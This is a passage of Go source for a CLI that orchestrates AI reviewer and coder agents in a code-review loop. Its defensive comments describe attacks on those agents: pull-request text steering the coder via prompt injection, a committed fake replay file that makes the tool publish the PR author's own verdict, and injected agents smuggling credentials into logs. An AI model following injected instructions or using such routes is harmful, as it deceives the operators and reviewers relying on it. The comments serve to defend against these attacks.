// fixpoint orchestrates an automated code-review cycle: reviewer agents
// report findings, a coder agent validates and fixes them, and the loop
// repeats until reviews come back clean. See fixpoint.yaml.
package main

import (
	"context"
	"errors"
	"flag"
	"fmt"
	"io"
	"os"
	"os/signal"
	"path/filepath"
	"regexp"
	"runtime"
	"runtime/debug"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"

	"github.com/dsaiko/fixpoint/internal/agent"
	"github.com/dsaiko/fixpoint/internal/config"
	"github.com/dsaiko/fixpoint/internal/gitenv"
	"github.com/dsaiko/fixpoint/internal/logstore"
	"github.com/dsaiko/fixpoint/internal/model"
	"github.com/dsaiko/fixpoint/internal/orchestrator"
	"github.com/dsaiko/fixpoint/internal/replay"
	"github.com/dsaiko/fixpoint/internal/runlog"
)

// Version, commit and date are stamped at link time by the release build
// (-ldflags -X). They are the only way a binary that was copied somewhere can
// say what it is, which matters here more than for most tools: the bundle
// search path resolves a config directory BESIDE the binary, so "which fixpoint
// is this and which bundle shipped with it" is one question.
//
// "dev" rather than a plausible-looking number: a build that was not made by
// the release pipeline must not claim to be a release.
var (
	version = "dev"
	commit  = "none"
	date    = "unknown"
)

// versionLine is what -version prints. Go's own build info fills in the module
// version for `go install`-ed binaries, which the ldflags do not reach.
func versionLine() string {
	v := version
	if v == "dev" {
		if bi, ok := debug.ReadBuildInfo(); ok && bi.Main.Version != "" && bi.Main.Version != "(devel)" {
			v = bi.Main.Version
		}
	}
	return fmt.Sprintf("fixpoint %s (commit %s, built %s, %s/%s, %s)",
		v, commit, date, runtime.GOOS, runtime.GOARCH, runtime.Version())
}

func main() {
	os.Exit(run(os.Args[1:], os.Stdout, os.Stderr))
}

// run executes the CLI and returns the process exit status: 0 on success,
// 2 when the loop ended with work left or ran out of rounds (and on usage
// errors, matching flag's convention), 1 for every failure or interruption.
// stdout carries requested output (--list); stderr carries the run log. Keeping
// them separate is what lets `fixpoint --list | grep` and shell completion work.
func run(args []string, stdout, stderr io.Writer) int {
	fs := flag.NewFlagSet("fixpoint", flag.ContinueOnError)
	fs.SetOutput(stderr)
	fs.Usage = func() {
		fmt.Fprintf(stderr, `fixpoint - automated code-review loop

Usage:
  fixpoint <config> [flags]     run a named config from the bundle search path
  fixpoint ./some.yaml [flags]  run a config by path
  fixpoint --list               list the configs available here
  fixpoint stats [dir]          what every agent has cost and found, across runs
  fixpoint completion <shell>   print a completion script (bash | zsh | fish)

Flags:
`)
		fs.PrintDefaults()
	}
	cfgPath := fs.String("config", "", "path to a config file (alternative to the positional name)")
	reviewOnly := fs.Bool("review-only", false, "run exactly one review round; never invoke the coder")
	maxIter := fs.Int("max-iterations", 0, "override loop.max_iterations (0 = use config)")
	baseRef := fs.String("base-ref", "", "override target.base_ref in git-diff mode; a trailing \"...\" means the merge base with HEAD (empty = use config)")
	gate := fs.String("gate", "", "override verify.gate: which language's toolchain the deterministic gate runs, by name under <bundle>/gates/ (empty = use config); replaces the config's commands")
	pr := fs.Int("pr", 0, "override target.pr in pr mode; which PR to review is per-invocation, so review-pr ships without a number (0 = use config, or the pull request of the checked-out branch when the config has none either)")
	targetPath := fs.String("target", "", "point a directory-mode run at a file or a directory; a file is reviewed as a document, shown to the panel in full (empty = use config)")
	outPath := fs.String("out", "", "where a create run writes its deliverable (default: DESIGN.md beside the assignment); an existing file is never overwritten")
	allowUntrustedFix := fs.Bool("allow-untrusted-fix", false, "permit fix rounds in pr mode; PR content is untrusted and can steer the coder via prompt injection")
	trustedTarget := fs.Bool("trusted-target", false, "assert the directory/git-diff target holds only trusted code, permitting fix rounds (fail-closed without this)")
	trustedBundle := fs.Bool("trusted-bundle", false, "assert only that the bundle files resolved from inside the target may be run; trusts no other target content and permits no fix round")
	agentsSandboxed := fs.Bool("agents-sandboxed", false, "assert that sandbox.command confines the agents, so a read-only agent may switch its own CLI's sandbox off (codex --sandbox danger-full-access); needs sandbox.command, refused in pr mode")
	sandboxChoice := fs.String("sandbox", "", "what confines the agents: auto (the default: the bundle's sandbox.command if it sets one, else fixpoint's own wrapper -- bubblewrap on Linux, sandbox-exec on macOS), builtin (always the own wrapper), or off (no own wrapper; unconfined unless the bundle sets sandbox.command); default from "+config.SandboxEnv)
	post := fs.Bool("post", false, "publish the review on the pull request as a COMMENT: findings become visible, no verdict is acted on")
	postRunDir := fs.String("post-run", "", "publish the review a FINISHED run already produced, from its .fixpoint/<run> directory; invokes no agent")
	postVerdict := fs.Bool("post-verdict", false, "with -post, publish the verdict itself -- approving, or requesting changes on someone's PR")
	postIfApproved := fs.Bool("post-if-approved", false, "publish only if the verdict is an approval, and nothing at all otherwise; combine with -post-verdict to have that approval carry the verdict (mutually exclusive with -post)")
	list := fs.Bool("list", false, "list the task configs on the search path with where each resolved from, and exit")
	porcelain := fs.Bool("porcelain", false, "with --list, emit a stable tab-separated form for scripts and shell completion")
	showVersion := fs.Bool("version", false, "print the version, commit and build date, and exit")
	continueDir := fs.String("continue", "", "implement: resume a project fixpoint built, replaying the outcomes recorded in its history; mutually exclusive with -out, -plan and -plan-only")
	planFile := fs.String("plan", "", "implement: run this validated plan instead of a planner session; it must carry provenance.design_sha256 matching -target")
	planOnly := fs.Bool("plan-only", false, "implement: plan and validate, write the plan into the run's artifacts, and stop -- no directory is claimed and no coder session is spent")
	noCoverageCheck := fs.Bool("no-coverage-check", false, "implement: proceed with a design whose outline the coverage rule cannot read; every report then says coverage: unchecked")
	replayDir := fs.String("replay", "", "re-run a FINISHED run from its .fixpoint/<run> recording: every agent reply is served from replay.jsonl, no agent is invoked and no quota is spent; needs -review-only for a review/fix config (a create config is replayable as it stands)")
	check := fs.Bool("check", false, "validate the configuration and exit without running")
	checkLive := fs.Bool("check-live", false, "validate the configuration, ping every agent, and exit without running")
	positionals, err := parseArgs(fs, args)
	if err != nil {
		// -h/-help is a request that was served, not a usage error: flag has
		// already printed the usage text, so exit successfully.
		if errors.Is(err, flag.ErrHelp) {
			return 0
		}
		return 2
	}

	runLog := newRunLogger(stderr)
	logf, logRaw := runLog.Logf(), runLog.Raw

	// Anchor the run at the project root -- the git root, or the nearest directory
	// holding a config bundle, found by walking up from the working directory. Every
	// relative path in the configuration resolves against it, so the same command
	// reviews the whole project whether it is run from the root or three
	// directories down.
	// Resolve git/gh/glab now, before a target has been fetched or written, so a
	// PATH entry inside the reviewed content cannot become the answer later
	// (review run 20260814-012440).
	gitenv.PinTools()
	cwd, err := os.Getwd()
	if err != nil {
		logf("working directory: %v", err)
		return 1
	}
	projectRoot, err := config.ProjectRoot(cwd)
	if err != nil {
		logf("project root: %v", err)
		return 1
	}
	resolver := config.NewResolver(projectRoot)

	// Modes that print something and exit, before any config is resolved.
	if code, handled := earlyExit(resolver, projectRoot, positionals, *list, *porcelain, *showVersion, stdout, stderr); handled {
		return code
	}

	// Publishing a finished run needs no configuration at all: everything it acts
	// on -- the pull request, the body, the anchors -- is recorded in that run's own
	// summary. Resolving a bundle here would let a config decide something about a
	// review that was already produced under a different one.
	if *postRunDir != "" {
		// Under the interrupt handler, like every other path that talks to a forge.
		// Without it postRun ran on context.Background: agent.Supervise puts a forge CLI
		// in its own process group, so a SIGINT delivered to fixpoint's foreground group
		// -- or a plain SIGTERM -- killed the parent while gh kept going, and the review
		// it was midway through publishing landed after the operator had stopped the
		// command and been told nothing.
		ctx, stop := installSignals(logf)
		defer stop()
		return postRun(ctx, *postRunDir, postFlags{verdict: *postVerdict, ifApproved: *postIfApproved}, logf)
	}

	name, err := configName(positionals, *cfgPath)
	if err != nil {
		logf("%v", err)
		fs.Usage()
		return 2
	}

	// Compile the effective configuration in one step: the flags are folded in by
	// LoadBundle, because an override changes what a valid configuration is (e.g.
	// -review-only exempts an all-once lens list from the recurring-lens rule) and
	// validation must therefore see the post-override value.
	paths, err := absPathFlags(map[string]string{
		"target": *targetPath, "out": *outPath, "plan": *planFile, "continue": *continueDir,
		"replay": *replayDir,
	})
	if err != nil {
		logf("%v", err)
		return 1
	}
	loaded, err := config.LoadBundle(resolver, name, projectRoot, config.Overrides{
		ReviewOnly:    *reviewOnly,
		MaxIterations: *maxIter,
		BaseRef:       *baseRef,
		Gate:          *gate,
		PR:            *pr,
		// No -pr typed at all: a pr-mode run with no number in its config then takes
		// the pull request of the checked-out branch. Resolved later, from inside the
		// orchestrator, because it runs git and gh in the target and must wait for the
		// target-integrity preflight -- see Orchestrator.resolvePR.
		//
		// Asked of the FLAG SET, not of the value: `-pr 0` is a number somebody
		// supplied -- a script whose `gh pr view -q .number` came back empty, say --
		// and reading it as "no flag" would scope the run to whatever pull request the
		// checkout happens to be on, publishing a review under the operator's identity
		// on a pull request nobody named. It falls to Validate's refusal instead
		// (review run 20260910-071016).
		PRFromBranch:      flagUnset(fs, "pr"),
		Target:            paths["target"],
		Out:               paths["out"],
		AllowUntrustedFix: *allowUntrustedFix,
		TrustedTarget:     *trustedTarget,
		TrustedBundle:     *trustedBundle,
		AgentsSandboxed:   *agentsSandboxed,
		Sandbox:           sandboxSetting(fs, *sandboxChoice),
		NoCoverageCheck:   *noCoverageCheck,
		PlanOnly:          *planOnly,
		Plan:              paths["plan"],
		Continue:          paths["continue"],
		Post:              *post,
		PostVerdict:       *postVerdict,
		PostIfApproved:    *postIfApproved,
	})
	if err != nil {
		logf("config: %v", err)
		return 1
	}
	cfg := loaded.Config
	logSource(logf, loaded)
	if !allowSuppliedPolicy(loaded, logf) {
		return 1
	}

	if err := loaded.Validate(); err != nil {
		logf("config: %v", err)
		return 1
	}

	// Install the operator's own redaction patterns before anything that can carry
	// a secret is logged or persisted. It happens here, after validation, because
	// Validate is what proves the patterns compile -- and this is still ahead of
	// every path below, so --check and --check-live get them too. The config-loading
	// errors logged above ran under the built-in rules alone; they quote bundle
	// paths, not agent or target content.
	extraRedactions, err := cfg.Logs.RedactPatterns()
	if err != nil {
		logf("config: %v", err)
		return 1
	}
	agent.SetExtraRedactions(extraRedactions)

	o, err := orchestrator.New(loaded, logf)
	if o != nil {
		o.WithProgress(runLog)
	}
	if err != nil {
		logf("startup validation: %v", err)
		return 1
	}

	ctx, stop := installSignals(logf)
	defer stop()

	// Attach the recording after startup validation, so a replay of a config that
	// does not even load fails for the reason it would have failed live -- and
	// under the interrupt handler, because the provenance probe below runs git
	// inside a directory whose provenance is the thing in question.
	if !attachReplay(ctx, o, cfg, paths["replay"], logf) {
		return 1
	}

	if *check {
		return checkOnly(ctx, o, cfg, logf)
	}

	if *checkLive {
		return checkLiveOnly(ctx, o, logf)
	}

	sum, err := o.Run(ctx)
	// Tear the handler down the instant the run is over, not at return. Everything
	// below is output; there is no step left to stop and no tree left to reconcile,
	// so an interrupt arriving here is not an in-run pause -- and with the watch
	// still live, the first would announce a pause that never happens and a second
	// would force-quit a run that already succeeded. The deferred stop() above stays
	// as the backstop for the early-return paths; stop is idempotent.
	stop()

	// The scoreboard prints even when the run failed: a partial run still spent
	// tokens and may have committed rounds, and that is exactly when the operator
	// needs to see what landed. It goes through logRaw rather than logf, which
	// stamps every line with a timestamp and would shred the column alignment --
	// but still under logMu, so no concurrent log line can split the table.
	if sum != nil {
		logRaw("\n" + agent.RedactSecrets(logstore.RenderRunTable(sum)))
	}
	// Ahead of the failure return: a replay that FAILED is exactly when the
	// divergence matters, because the usual cause is the recording having no reply
	// for an invocation this build makes -- and that is a sentence, not a stack.
	reportDivergence(o, logf)
	if err != nil {
		logf("run failed: %v", err)
		return 1
	}
	logOutcome(sum, logf)
	return model.ExitCodeFor(sum)
}

// attachReplay points the run at a finished run's recording and reports whether
// it may proceed.
//
// The two refusals are not ceremony. A replay can restore what an agent SAID and
// nothing it DID, so the roles that earn their keep by editing the target -- the
// coder in a fix round, the planner and coder of an implement run -- would be
// replayed into a tree that has none of their edits: the gate would then check
// unedited code, the round would commit nothing, and the summary would describe a
// fix that exists only in prose. That is a fabricated run, not a degraded one, so
// it is refused here at startup rather than discovered per-step. internal/replay
// keeps the same rule as defense in depth, for a caller that does not come
// through this path.
func attachReplay(ctx context.Context, o *orchestrator.Orchestrator, cfg *config.Config, dir string, logf func(string, ...any)) bool {
	// No -replay is the ordinary live run, and answering that here rather than at
	// the call site keeps run() a readable sequence of steps.
	if dir == "" {
		return true
	}
	// The same provenance rule -post-run applies to a run directory, and for a
	// sharper reason. A recording cannot be authenticated -- it is only files -- and
	// a pull request that commits .fixpoint/<ts>/replay.jsonl gets it written into
	// the worktree by `gh pr checkout` whatever .gitignore says. Replay it and the
	// PR author's own text is served into contract extraction, the matcher, the
	// verdict rule and the review body: the author has written its own review. The
	// prompt-digest mismatch is the only tell, and it is reported AFTER the run has
	// produced that verdict. Worse, the replayed run writes a fresh, untracked run
	// directory of its own, so a later -post-run over it passes committedRun and
	// publishes the author's verdict and line comments under the operator's
	// identity. Refused here, before a single reply is served.
	if why := replayFromCommittedRun(ctx, dir); why != "" {
		logf("refusing to run: %s", why)
		return false
	}
	if cfg.IsImplement() {
		logf("refusing to run: -replay cannot drive an implement run. Its planner and coder BUILD a project, and the recording holds what they said, not the files they wrote -- replaying it would report a project that was never built.")
		return false
	}
	if !cfg.Loop.ReviewOnly && !cfg.IsCreate() {
		logf("refusing to run: -replay needs -review-only. A fix round edits the target and the recording holds the coder's reply but not its edits, so the gate would check an unedited tree and the round would commit nothing while the summary claimed a fix. Add -review-only to replay this run's review rounds.")
		return false
	}
	if cfg.Review.Post {
		logf("refusing to run: -replay cannot publish. Every reply comes from the recording, so no reviewer read this code and the verdict is not a review anybody produced. Drop -post / -post-if-approved; to publish the recorded run itself, use -post-run on it.")
		return false
	}
	src, err := replay.Load(dir)
	if err != nil {
		logf("replay: %v", err)
		return false
	}
	o.WithReplay(src)
	logf("replay: serving %d recorded agent invocation(s) from %s -- no agent runs and no quota is spent", src.Steps(), dir)
	return true
}

// reportDivergence says how the replayed run differed from the one it was
// recorded from. It prints nothing for a live run, and nothing for a replay that
// lined up exactly.
//
// It exists because both kinds of divergence are INVISIBLE in the summary. A
// replay that used fewer steps than were recorded produces a perfectly ordinary
// scoreboard -- the run converged, nothing failed -- and the fact that two
// reviewers were never consulted is the most interesting thing that happened. The
// same goes for a prompt that no longer hashes to the recorded one: the reply is
// then an answer to a question this build does not ask, and every conclusion drawn
// from the run rests on that.
func reportDivergence(o *orchestrator.Orchestrator, logf func(string, ...any)) {
	src := o.Replaying()
	if src == nil {
		return
	}
	d := src.Divergence()
	if !d.Any() {
		logf("replay: matched the recording exactly")
		return
	}
	if n := len(d.PromptChanged); n > 0 {
		logf("replay: %d invocation(s) were served a reply recorded against a DIFFERENT prompt -- this build renders the prompt differently than the recorded run did, so those replies answer a question it no longer asks:", n)
		for _, k := range d.PromptChanged {
			logf("  %s", k)
		}
	}
	if n := len(d.Refused); n > 0 {
		logf("replay: %d invocation(s) had no reply in the recording, and failed as steps -- the replayed run is asking for something the recorded one never did:", n)
		for _, k := range d.Refused {
			logf("  %s", k)
		}
	}
	if n := len(d.Unserved); n > 0 {
		logf("replay: %d recorded invocation(s) were never asked for -- the replayed run took a shorter path than the recorded one:", n)
		for _, k := range d.Unserved {
			logf("  %s", k)
		}
	}
}

// logOutcome prints the one-line, timestamped, greppable outcome that goes
// alongside the scoreboard: the table is for a human reading the tail, this is
// what a log scraper matches.
func logOutcome(sum *model.RunSummary, logf func(string, ...any)) {
	// The closing round is counted separately -- it runs after the outcome is
	// decided, so folding it in would overstate how long convergence took.
	loopRounds, closing, commits := 0, 0, 0
	for _, r := range sum.Rounds {
		if r.Final {
			closing++
		} else {
			loopRounds++
		}
		// Counted the way the scoreboard counts (logstore/runtable.go): every commit
		// the round made, falling back to CommitSHA only when Commits is empty, so the
		// outcome line and the table above it cannot disagree about whether the run
		// committed anything.
		if n := len(r.Commits); n > 0 {
			commits += n
		} else if r.CommitSHA != "" {
			commits++
		}
	}
	done := fmt.Sprintf("done: %s after %d round(s)", sum.Termination, loopRounds)
	if closing > 0 {
		done += " + closing round"
	}
	logf("%s", done)
	if sum.Termination != model.TermAllRejected {
		return
	}
	// Exit 3, NOT 0. "The coder rejected every finding" is not "the code is clean"
	// -- it could equally mean the reviewers are miscalibrated or the coder was
	// unwilling, so automation keying on exit 0 would read a stalled run as a
	// converged one.
	//
	// It does NOT follow that nothing changed, and saying so when something did is
	// worse than saying nothing: all-rejected is a verdict on the LAST loop round
	// only, so earlier rounds may have committed fixes, and the closing round's
	// actionable lenses commit after the outcome is already decided. In either case
	// those commits are in history, and an operator told "no changes were made"
	// would not push or report them.
	if commits > 0 {
		logf("the loop rejected every finding in its last round; %d commit(s) from earlier rounds and the closing round remain", commits)
		return
	}
	logf("no changes were made: the coder rejected every finding this round")
}

// checkOnly implements --check: report how much material a run would review
// against the real target, then exit without invoking an agent.
func checkOnly(ctx context.Context, o *orchestrator.Orchestrator, cfg *config.Config, logf func(string, ...any)) int {
	// The estimate below runs git against the target, so it needs the same
	// target-integrity gates a real run applies before its first git command:
	// otherwise the command documented as invoking no agent is the one that runs a
	// repo-supplied filter.<name>.clean while git normalizes the worktree for the
	// diff, or that reports on whatever tree a core.worktree redirect points at.
	// It is the no-agent variant because this path launches no CLI inside the
	// target -- an agent's own git commands are the wider half of that exposure.
	if err := o.PreflightGuardsNoAgent(ctx); err != nil {
		logf("target: %v", err)
		return 1
	}
	// Then the pull request of the checked-out branch, if that is where the number
	// is coming from: it runs git and gh in the target, so it belongs behind the
	// gate above and ahead of the scope line, which reports it.
	if err := o.ResolvePR(ctx); err != nil {
		logf("%v", err)
		return 1
	}
	// The scope line is the point of running --check against a real target: a
	// base_ref that resolves to the wrong commit is a VALID configuration, so
	// validation alone cannot catch it and the run's first round would spend real
	// money reviewing the wrong diff. A base that does not resolve at all fails
	// here rather than at round 1.
	scope, err := o.Scope(ctx)
	if err != nil {
		logf("target: %v", err)
		return 1
	}
	logf("scope: %s", scope)
	// A review-only config has no coder at all, so say that rather than printing an
	// empty name -- "coder " reads like a lookup that failed.
	who := "no coder (review only)"
	if cfg.Roles.Coder.Agent != "" {
		who = "coder " + cfg.Roles.Coder.Agent
	}
	if j := cfg.Roles.Judge.Agent; j != "" {
		who += ", judge " + j
	}
	if cfg.IsCreate() {
		// A create run has no lenses and no coder by design; describing it in the
		// loop's vocabulary would print "0 review lens(es), no coder" for a
		// perfectly-shaped config and send the operator hunting for a problem.
		objections := "no objection pass"
		if cfg.Create.Objections > 0 {
			objections = "1 objection pass"
		}
		logf("configuration OK: create pipeline -- pool of %d, editor %s, %s",
			len(cfg.Roles.Review.Agents), cfg.Roles.Editor.Agent, objections)
		return 0
	}
	if cfg.IsImplement() {
		// Same courtesy as create: an implement run has no lenses by design.
		gate := "ungated (asserted)"
		if n := len(cfg.Verify.Commands); n > 0 {
			gate = fmt.Sprintf("%d gate command(s), clean_check %s", n, cfg.Implement.CleanCheck)
		}
		logf("configuration OK: implement pipeline -- planner %s, coder %s, %s",
			cfg.Roles.Planner.Agent, cfg.Roles.Coder.Agent, gate)
		logf("NOTE: an implement run needs -trusted-target (the design steers a coder) and -out <fresh directory>")
		return 0
	}
	logf("configuration OK: %d review lens(es), %s, strategy %s",
		len(cfg.Roles.Review.Prompts), who, cfg.Roles.Review.Strategy)
	// --check is static, so the fix-trust gate has not fired -- but reporting
	// "configuration OK" for a run that will refuse to start on its first step is a
	// half-truth the operator finds out about after waiting for a PR checkout.
	if !cfg.Loop.ReviewOnly {
		switch {
		case cfg.Target.Mode == config.ModePR && !cfg.Loop.AllowUntrustedFix:
			logf("NOTE: fix rounds over a pull request need -allow-untrusted-fix; this run would refuse to start without it")
		case cfg.Target.Mode != config.ModePR && !cfg.Loop.TrustedTarget && !cfg.Loop.AllowUntrustedFix:
			logf("NOTE: fix rounds need -trusted-target; this run would refuse to start without it")
		}
	}
	return 0
}

// newRunLogger is the constructor run() uses for its writers. It is a variable
// so a test can wrap them: the table's own writer is what lets a full-CLI test
// drive a concurrent log line into the window the scoreboard write holds open,
// and going through it is what pins the scoreboard to the locked path at all --
// a table written straight to stderr would never reach the wrapper.
var newRunLogger = newLogger

// newLogger builds the run's output: one runlog.Log over stderr, which renders
// the run's phase structure and holds the single mutex every writer shares.
//
// It is a function rather than a closure inside run() so a test can drive it
// against a writer of its own and pin that lock -- the interleaving it prevents
// needs a concurrent writer, which a normal run only has in a window (the
// end-of-run table racing the signal handler) that a full-CLI test cannot open on
// demand.
//
// Redaction and terminal escaping are installed as the log's transform rather than
// applied at each call site: reviewer, coder and git errors flow through here
// verbatim, and a prompt-injected agent can smuggle a credential into one (e.g.
// inside an invalid severity that validateReviewFindings echoes back). Persisted
// logs already mask these; stderr and CI console logs must too.
//
// Escaping runs after redaction, so the mask itself is never split by an escape,
// and so a name embedding ESC/CSI cannot scroll the other entries of a refusal off
// the screen and get trust asserted on a listing it drew. The log adds its own
// color AFTER this transform, which is what keeps agent text unable to forge it.
func newLogger(stderr io.Writer) *runlog.Log {
	return runlog.New(stderr).Transform(func(s string) string {
		return agent.EscapeTerminal(agent.RedactSecrets(s))
	})
}

// absPathFlags resolves the -target and -out flags against the OPERATOR's
// working directory, because only this layer knows it: config anchors relative
// paths against the project root, which is not where the flag was typed when
// fixpoint runs from a subdirectory. Empty stays empty -- "use config".
func absPathFlags(flags map[string]string) (map[string]string, error) {
	out := make(map[string]string, len(flags))
	for name, v := range flags {
		if v == "" {
			out[name] = ""
			continue
		}
		abs, err := filepath.Abs(v)
		if err != nil {
			return nil, fmt.Errorf("-%s: %w", name, err)
		}
		out[name] = abs
	}
	return out, nil
}

// checkLiveOnly is --check-live: static validation has passed, so this pings every
// agent and exits.
//
// The target questions are settled BEFORE the ping, because a ping LAUNCHES each
// configured agent command -- and on a fork's checkout those commands can come
// from the pull request's own bundle. This path could reach Ping with no pull
// request number at all once validation stopped requiring one, which is what
// left it unauthorized (review run 20260909-224407).
func checkLiveOnly(ctx context.Context, o *orchestrator.Orchestrator, logf func(string, ...any)) int {
	// -check-live IS the ping, and a replay suppresses pinging. Reporting "all
	// agents responding" without having asked any of them would be the one answer
	// this command must never give.
	if o.Replaying() != nil {
		logf("refusing to run: -check-live and -replay contradict each other. -check-live exists to invoke every agent; -replay exists to invoke none. Drop one.")
		return 1
	}
	logf("static validation OK; pinging agents...")
	// One call, because the repository must not be let go between authorizing the
	// checkout and launching agents into it.
	if err := o.ResolveAndPing(ctx); err != nil {
		logf("check-live: %v", err)
		return 1
	}
	logf("check-live OK: all agents responding")
	return 0
}

// contradictoryFlags refuses combinations the flag package cannot express.
//
// -post and -post-if-approved are contradictory instructions about one act, and
// neither precedence is defensible: -post over the gate publishes a review the
// operator asked to have withheld, and the gate over -post withholds one they
// asked to have published. Nor can it be caught further in -- Overrides.apply
// folds the gate into Review.Post, so by the time a configuration exists the two
// are one field.
//
// It writes the refusal itself, the way flag writes its own: run treats every
// error from parseArgs as a silent exit 2, because flag has already printed
// whatever it rejected.
//
// An empty -sandbox is refused here for the same reason: it is what
// -sandbox "$UNSET" passes, and past this point "" means "leave the bundle's
// configuration alone", which without a sandbox.command is unconfined.
func contradictoryFlags(fs *flag.FlagSet) error {
	if f := fs.Lookup("sandbox"); f != nil && !flagUnset(fs, "sandbox") && strings.TrimSpace(f.Value.String()) == "" {
		err := errors.New("-sandbox was given an empty value (an unset shell variable?); pass auto, builtin or off, or leave the flag out")
		_, _ = fmt.Fprintln(fs.Output(), err)
		return err
	}
	if !flagTrue(fs, "post") || !flagTrue(fs, "post-if-approved") {
		return nil
	}
	err := errors.New("-post and -post-if-approved contradict each other: one publishes every review, the other only an approval. Pass exactly one")
	_, _ = fmt.Fprintln(fs.Output(), err)
	return err
}

// flagTrue reports whether a boolean flag ended up true, however it was written
// -- -post, -post=true, or a default somebody restated.
func flagTrue(fs *flag.FlagSet, name string) bool {
	f := fs.Lookup(name)
	return f != nil && f.Value.String() == "true"
}

// sandboxSetting is -sandbox when it was typed, and FIXPOINT_SANDBOX otherwise.
// The variable is read here, from the invocation, and never from YAML: a config
// can come from the repository under review, and the choice of confinement must
// not.
func sandboxSetting(fs *flag.FlagSet, typed string) string {
	if !flagUnset(fs, "sandbox") {
		return typed
	}
	if env := strings.TrimSpace(os.Getenv(config.SandboxEnv)); env != "" {
		return env
	}
	return config.SandboxAuto
}

// flagUnset reports whether the named flag was left off the command line, which
// a zero value cannot tell apart from a default somebody typed.
func flagUnset(fs *flag.FlagSet, name string) bool {
	supplied := false
	fs.Visit(func(f *flag.Flag) {
		if f.Name == name {
			supplied = true
		}
	})
	return !supplied
}

// forceQuit ends the process on a second interrupt, with the interrupted run's
// exit status. It is a variable so the second-signal path can be tested at all:
// an in-process os.Exit would take the test binary with it.
var forceQuit = func() { os.Exit(1) }

// installSignals is the constructor run() uses for its interrupt handler. It is a
// variable for the same reason newRunLogger is: whether the handler is still
// installed while the end-of-run output prints is not observable from outside the
// process -- the stdlib exposes no way to ask whether a signal has a handler, and
// sending a real one to find out kills the test binary on exactly the path that
// should pass -- so a test wraps this to watch stop() land before the scoreboard.
var installSignals = notifySignals

// notifySignals returns a context canceled by the first SIGINT/SIGTERM, and
// keeps a SECOND one fatal. It replaces signal.NotifyContext, whose relay
// goroutine cancels once and then RETURNS while its signal.Notify registration
// stays installed: Go's default die-on-SIGINT behavior is disabled for the rest
// of the process, so every later Ctrl-C -- and SIGTERM, so plain `kill` too -- is
// buffered and dropped, leaving only SIGKILL.
//
// That matters precisely in the window the first signal opens. Interruption
// reconciliation deliberately runs on a FRESH context (the run's is canceled) and
// is bounded only per git operation, several operations deep; on a large
// repository, or if one of them wedges, the operator has asked to stop and must
// still be able to ask again. The returned stop func unregisters the handler and
// releases the goroutine; it is idempotent, so the caller can tear the handler
// down as soon as the run is over and still defer it as a backstop.
func notifySignals(logf func(string, ...any)) (context.Context, func()) {
	ctx, cancel := context.WithCancel(context.Background())
	// Buffered: signal delivery never blocks, and a second signal arriving while
	// the first is being handled must not be dropped.
	ch := make(chan os.Signal, 2)
	signal.Notify(ch, os.Interrupt, syscall.SIGTERM)
	done := make(chan struct{})
	stopped := make(chan struct{})
	go func() {
		defer close(stopped)
		watchSignals(ch, done, logf, cancel)
	}()
	// once, so the caller can both tear down at the end of the run and defer the
	// same func: a second close(done) would panic.
	var once sync.Once
	return ctx, func() {
		once.Do(func() {
			// The order is the whole point: stop delivery, release the goroutine, and wait
			// for it to acknowledge before canceling. Canceling while the goroutine can
			// still run leaves it racing the caller's normal exit -- with nothing to join
			// on, a queued signal could force-quit the process out from under a run that
			// had already succeeded.
			signal.Stop(ch)
			close(done)
			<-stopped
			cancel()
		})
	}
}

// watchSignals runs the interrupt state machine until done is closed: the first
// signal announces the pause and cancels the run, a second quits outright, and a
// signal still queued when teardown starts is discarded. It is a separate
// function so a test can own both channels and pin the exact interleaving the
// tie-break below exists for -- driving it through real process signals can only
// hope to land in that window, and silently passes when it misses.
func watchSignals(ch <-chan os.Signal, done <-chan struct{}, logf func(string, ...any), cancel context.CancelFunc) {
	// Count the interrupts here rather than reading them back off ctx.Err(): the
	// stop func cancels that same context, so a canceled ctx cannot tell "the
	// operator asked twice" apart from "the run finished and tore the handler
	// down", and mistaking the latter for a second interrupt would force-quit a
	// successful run with exit 1.
	handled := 0
	for {
		select {
		case <-done:
			return
		case <-ch:
			// Teardown wins a tie. When a signal lands just as the run returns both
			// channels are ready and select picks at random; the run is already over,
			// so acting on that signal would either announce a pause that never
			// happens or quit on what is really the first interrupt.
			select {
			case <-done:
				return
			default:
			}
			handled++
			if handled == 1 {
				// Cancel BEFORE announcing, and announce through announcef() rather than
				// logf: the operator's stop request must not be contingent on a writer that
				// may never drain.
				cancel()
				// Name what the pause is: the run does not stop the instant the signal
				// lands, it stops the current step and then reconciles the tree.
				announcef(logf, "interrupted: stopping after the current step, then stashing any edits so the tree is left clean -- interrupt again to quit immediately")
				continue
			}
			announcef(logf, "interrupted again: quitting now; the working tree may be left dirty (check `git status` and `git stash list`)")
			forceQuit()
		}
	}
}

// announceGrace bounds how long the interrupt state machine waits for one of its
// announcements to reach stderr before carrying on without it. Long enough that
// an ordinary write to a terminal, file or draining pipe always lands, short
// enough that a wedged one cannot hold the escape hatch shut.
const announceGrace = 2 * time.Second

// announce writes an interrupt announcement on its own goroutine and waits at
// most announceGrace for it, so no step of the interrupt state machine is gated
// on stderr. logf takes the log mutex and then writes: against a piped stderr
// whose consumer has stopped reading -- or with a reviewer goroutine already
// parked inside such a write while holding that lock -- the call never returns.
// Waiting on it in the watch is what would break the advertised escape, because
// the second interrupt is precisely the one an operator sends once the process
// looks wedged: the watch would stall mid-announcement, the second signal would
// sit in the buffered channel unread, forceQuit would never run, and stop()'s
// join on the watch would hang with it. The abandoned goroutine still writes if
// stderr ever drains, and dies with the process if it does not.
//
// Abandoning it while it holds the log mutex costs nothing extra, which is why
// the announcement keeps going through logf rather than around the lock. Every
// other writer -- reviewer heartbeats, the end-of-run scoreboard -- targets the
// SAME stderr, and writes to one descriptor serialize in the kernel anyway: a
// consumer that has stopped reading blocks them at the write whether or not the
// mutex is free, and one that resumes lets the parked announcement finish and
// release it. Writing announcements off-mutex would therefore not rescue a
// single line of output, and would forfeit what the one lock buys (newLogger):
// a concurrent line splitting the scoreboard's columns.
func announcef(logf func(string, ...any), format string, args ...any) {
	written := make(chan struct{})
	go func() {
		defer close(written)
		logf(format, args...)
	}()
	select {
	case <-written:
	case <-time.After(announceGrace):
	}
}

// configName picks the config to run from the positional argument or -config.
// Both together is an error rather than a silent precedence rule: which one won
// decides what gets reviewed and whether fixes are permitted, so a caller must
// not have to guess.
func configName(names []string, flagPath string) (string, error) {
	switch {
	case len(names) > 1:
		return "", fmt.Errorf("expected one config name, got %d: %v", len(names), names)
	case len(names) == 1 && flagPath != "":
